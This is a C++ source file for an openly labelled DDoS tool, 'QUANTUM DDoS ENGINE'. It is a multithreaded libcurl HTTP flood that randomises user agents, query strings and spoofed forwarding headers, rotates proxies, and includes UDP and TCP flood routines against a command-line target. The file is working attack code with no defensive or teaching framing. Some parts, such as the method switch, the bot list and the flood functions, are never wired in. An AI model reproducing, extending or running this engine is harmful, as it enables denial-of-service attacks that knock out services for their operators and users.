// ddos_engine.cpp - High Performance DDoS Engine
#include <iostream>
#include <string>
#include <thread>
#include <vector>
#include <atomic>
#include <chrono>
#include <cstring>
#include <fstream>
#include <random>
#include <mutex>
#include <iomanip>

#ifdef _WIN32
    #include <winsock2.h>
    #include <ws2tcpip.h>
    #pragma comment(lib, "ws2_32.lib")
#else
    #include <sys/socket.h>
    #include <netinet/in.h>
    #include <netinet/ip.h>
    #include <netinet/tcp.h>
    #include <arpa/inet.h>
    #include <unistd.h>
    #include <netdb.h>
#endif

#include <curl/curl.h>
#include <openssl/ssl.h>
#include <openssl/err.h>

class DDoSEngine {
private:
    std::string target;
    int port;
    int duration;
    int threads;
    std::string method;
    std::vector<std::string> proxies;
    std::vector<std::string> bots;
    std::atomic<uint64_t> requestCount{0};
    std::atomic<uint64_t> successCount{0};
    std::atomic<uint64_t> failCount{0};
    std::atomic<bool> running{true};
    std::mutex logMutex;
    
    // Random generators
    std::random_device rd;
    std::mt19937 gen;
    std::uniform_int_distribution<> portDist;
    std::uniform_int_distribution<> sizeDist;
    
public:
    DDoSEngine(std::string t, int p, int d, int th, std::string m) 
        : target(t), port(p), duration(d), threads(th), method(m), gen(rd()),
          portDist(1024, 65535), sizeDist(64, 4096) {
        
        std::cout << "╔════════════════════════════════════════════╗\n";
        std::cout << "║    QUANTUM DDoS ENGINE v3.0               ║\n";
        std::cout << "║    Target: " << std::setw(25) << target << " ║\n";
        std::cout << "║    Port: " << std::setw(27) << port << " ║\n";
        std::cout << "║    Duration: " << std::setw(23) << duration << "s ║\n";
        std::cout << "║    Threads: " << std::setw(24) << threads << " ║\n";
        std::cout << "║    Method: " << std::setw(25) << method << " ║\n";
        std::cout << "╚════════════════════════════════════════════╝\n";
    }
    
    void loadProxies(const std::string& filename) {
        std::ifstream file(filename);
        std::string line;
        while(std::getline(file, line)) {
            if(!line.empty()) {
                proxies.push_back(line);
            }
        }
        std::cout << "[+] Loaded " << proxies.size() << " proxies\n";
    }
    
    void loadBots(const std::string& filename) {
        std::ifstream file(filename);
        std::string line;
        while(std::getline(file, line)) {
            if(!line.empty()) {
                bots.push_back(line);
            }
        }
        std::cout << "[+] Loaded " << bots.size() << " bots\n";
    }
    
    void start() {
        std::vector<std::thread> workerThreads;
        
        // Start workers
        for(int i = 0; i < threads; i++) {
            workerThreads.emplace_back(&DDoSEngine::worker, this, i);
        }
        
        // Monitor thread
        std::thread monitor(&DDoSEngine::monitor, this);
        
        // Run for duration
        std::this_thread::sleep_for(std::chrono::seconds(duration));
        running = false;
        
        // Join all threads
        monitor.join();
        for(auto& t : workerThreads) {
            t.join();
        }
        
        printStats();
    }
    
private:
    void worker(int id) {
        CURL* curl = curl_easy_init();
        if(!curl) return;
        
        // Setup common curl options
        curl_easy_setopt(curl, CURLOPT_TIMEOUT, 5L);
        curl_easy_setopt(curl, CURLOPT_CONNECTTIMEOUT, 3L);
        curl_easy_setopt(curl, CURLOPT_FOLLOWLOCATION, 1L);
        curl_easy_setopt(curl, CURLOPT_MAXREDIRS, 5L);
        curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
        curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);
        curl_easy_setopt(curl, CURLOPT_TCP_FASTOPEN, 1L);
        
        // HTTP/2 support
        curl_easy_setopt(curl, CURLOPT_HTTP_VERSION, CURL_HTTP_VERSION_2_0);
        
        // Disable signals for multithreading
        curl_easy_setopt(curl, CURLOPT_NOSIGNAL, 1L);
        
        // Random user agents
        std::vector<std::string> uas = {
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36"
        };
        
        while(running) {
            std::string url = "http://" + target + ":" + std::to_string(port) + 
                             "/?" + randomString(8) + "=" + randomString(12);
            
            // Set URL
            curl_easy_setopt(curl, CURLOPT_URL, url.c_str());
            
            // Random user agent
            curl_easy_setopt(curl, CURLOPT_USERAGENT, 
                           uas[rand() % uas.size()].c_str());
            
            // Random headers
            struct curl_slist* headers = nullptr;
            headers = curl_slist_append(headers, ("X-Forwarded-For: " + randomIP()).c_str());
            headers = curl_slist_append(headers, ("X-Real-IP: " + randomIP()).c_str());
            headers = curl_slist_append(headers, "Accept: text/html,application/xhtml+xml,*/*;q=0.8");
            headers = curl_slist_append(headers, "Accept-Language: en-US,en;q=0.5");
            headers = curl_slist_append(headers, "Accept-Encoding: gzip, deflate, br");
            headers = curl_slist_append(headers, "DNT: 1");
            headers = curl_slist_append(headers, "Connection: keep-alive");
            headers = curl_slist_append(headers, "Upgrade-Insecure-Requests: 1");
            headers = curl_slist_append(headers, "Cache-Control: no-cache");
            headers = curl_slist_append(headers, "Pragma: no-cache");
            
            curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
            
            // Use proxy if available
            if(!proxies.empty()) {
                std::string proxy = proxies[rand() % proxies.size()];
                curl_easy_setopt(curl, CURLOPT_PROXY, proxy.c_str());
                curl_easy_setopt(curl, CURLOPT_PROXYTYPE, CURLPROXY_HTTP);
            }
            
            // Perform request
            CURLcode res = curl_easy_perform(curl);
            
            requestCount++;
            if(res == CURLE_OK) {
                successCount++;
            } else {
                failCount++;
            }
            
            curl_slist_free_all(headers);
        }
        
        curl_easy_cleanup(curl);
    }
    
    void monitor() {
        auto startTime = std::chrono::steady_clock::now();
        uint64_t lastRequests = 0;
        
        while(running) {
            std::this_thread::sleep_for(std::chrono::seconds(1));
            
            auto now = std::chrono::steady_clock::now();
            auto elapsed = std::chrono::duration_cast<std::chrono::seconds>(now - startTime).count();
            
            uint64_t currentRequests = requestCount.load();
            uint64_t rps = currentRequests - lastRequests;
            lastRequests = currentRequests;
            
            double percent = (elapsed * 100.0) / duration;
            
            std::lock_guard<std::mutex> lock(logMutex);
            
            // Progress bar
            int barWidth = 50;
            int pos = barWidth * percent / 100;
            
            std::cout << "\r[";
            for(int i = 0; i < barWidth; i++) {
                if(i < pos) std::cout << "█";
                else if(i == pos) std::cout << "█";
                else std::cout << "░";
            }
            std::cout << "] " << std::fixed << std::setprecision(1) << percent << "% ";
            std::cout << "RPS: " << rps << " | Total: " << currentRequests;
            std::cout.flush();
        }
        std::cout << "\n";
    }
    
    void printStats() {
        std::cout << "\n╔════════════════════════════════════════════╗\n";
        std::cout << "║              ATTACK COMPLETE              ║\n";
        std::cout << "╠════════════════════════════════════════════╣\n";
        std::cout << "║ Total Requests: " << std::setw(18) << requestCount.load() << " ║\n";
        std::cout << "║ Successful: " << std::setw(22) << successCount.load() << " ║\n";
        std::cout << "║ Failed: " << std::setw(26) << failCount.load() << " ║\n";
        std::cout << "║ Average RPS: " << std::setw(20) 
                  << (requestCount.load() / duration) << " ║\n";
        std::cout << "╚════════════════════════════════════════════╝\n";
    }
    
    std::string randomString(int length) {
        static const char charset[] = 
            "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
        std::string result;
        result.reserve(length);
        
        for(int i = 0; i < length; i++) {
            result += charset[rand() % (sizeof(charset) - 1)];
        }
        return result;
    }
    
    std::string randomIP() {
        return std::to_string(rand() % 255) + "." +
               std::to_string(rand() % 255) + "." +
               std::to_string(rand() % 255) + "." +
               std::to_string(rand() % 255);
    }
    
    void udpFlood() {
        // UDP flood implementation
        #ifdef _WIN32
        WSADATA wsaData;
        WSAStartup(MAKEWORD(2, 2), &wsaData);
        #endif
        
        int sock = socket(AF_INET, SOCK_DGRAM, 0);
        
        struct sockaddr_in addr;
        addr.sin_family = AF_INET;
        addr.sin_port = htons(port);
        inet_pton(AF_INET, target.c_str(), &addr.sin_addr);
        
        char packet[1024];
        memset(packet, rand() % 256, sizeof(packet));
        
        while(running) {
            sendto(sock, packet, sizeof(packet), 0, 
                   (struct sockaddr*)&addr, sizeof(addr));
            requestCount++;
        }
        
        #ifdef _WIN32
        closesocket(sock);
        WSACleanup();
        #else
        close(sock);
        #endif
    }
    
    void tcpFlood() {
        // TCP flood implementation
        while(running) {
            #ifdef _WIN32
            WSADATA wsaData;
            WSAStartup(MAKEWORD(2, 2), &wsaData);
            #endif
            
            int sock = socket(AF_INET, SOCK_STREAM, 0);
            
            struct sockaddr_in addr;
            addr.sin_family = AF_INET;
            addr.sin_port = htons(port);
            inet_pton(AF_INET, target.c_str(), &addr.sin_addr);
            
            if(connect(sock, (struct sockaddr*)&addr, sizeof(addr)) == 0) {
                std::string req = "GET / HTTP/1.1\r\nHost: " + target + "\r\n\r\n";
                send(sock, req.c_str(), req.length(), 0);
                requestCount++;
            }
            
            #ifdef _WIN32
            closesocket(sock);
            #else
            close(sock);
            #endif
        }
    }
};

int main(int argc, char* argv[]) {
    if(argc < 6) {
        std::cout << "Usage: " << argv[0] 
                  << " <target> <port> <duration> <threads> <method> [--proxies file] [--bots file]\n";
        return 1;
    }
    
    std::string target = argv[1];
    int port = std::stoi(argv[2]);
    int duration = std::stoi(argv[3]);
    int threads = std::stoi(argv[4]);
    std::string method = argv[5];
    
    DDoSEngine engine(target, port, duration, threads, method);
    
    // Load proxies if specified
    for(int i = 6; i < argc; i++) {
        if(std::string(argv[i]) == "--proxies" && i + 1 < argc) {
            engine.loadProxies(argv[i + 1]);
            i++;
        }
        if(std::string(argv[i]) == "--bots" && i + 1 < argc) {
            engine.loadBots(argv[i + 1]);
            i++;
        }
    }
    
    engine.start();
    return 0;
}